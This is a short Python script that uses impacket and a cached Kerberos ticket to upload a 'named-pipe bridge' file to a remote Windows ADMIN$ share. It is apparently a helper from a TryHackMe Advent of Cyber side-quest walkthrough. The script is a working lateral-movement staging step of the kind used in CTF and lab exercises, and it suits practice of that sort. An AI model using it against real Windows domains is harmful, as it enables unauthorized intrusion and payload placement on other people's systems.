#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Upload the named-pipe bridge source to an authorized Windows ADMIN$ share."""

import argparse
import os
from pathlib import Path

from impacket.smbconnection import SMBConnection


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--parent-ip", required=True)
    parser.add_argument("--parent-name", required=True)
    parser.add_argument("--username", required=True)
    parser.add_argument("--domain", required=True)
    parser.add_argument("--source", type=Path, required=True)
    parser.add_argument("--remote-path", required=True,
                        help="path relative to ADMIN$, for example Temp\\bridge.ps1")
    args = parser.parse_args()
    if not os.environ.get("KRB5CCNAME"):
        parser.error("KRB5CCNAME must point to a valid CIFS ccache")
    conn = SMBConnection(args.parent_name, args.parent_ip, sess_port=445, timeout=20)
    conn.kerberosLogin(args.username, "", args.domain, useCache=True)
    with args.source.open("rb") as source:
        conn.putFile("ADMIN$", args.remote_path, source.read)
    print(f"Uploaded {args.source.name} to ADMIN$\\{args.remote_path}")
    conn.logoff()


if __name__ == "__main__":
    main()
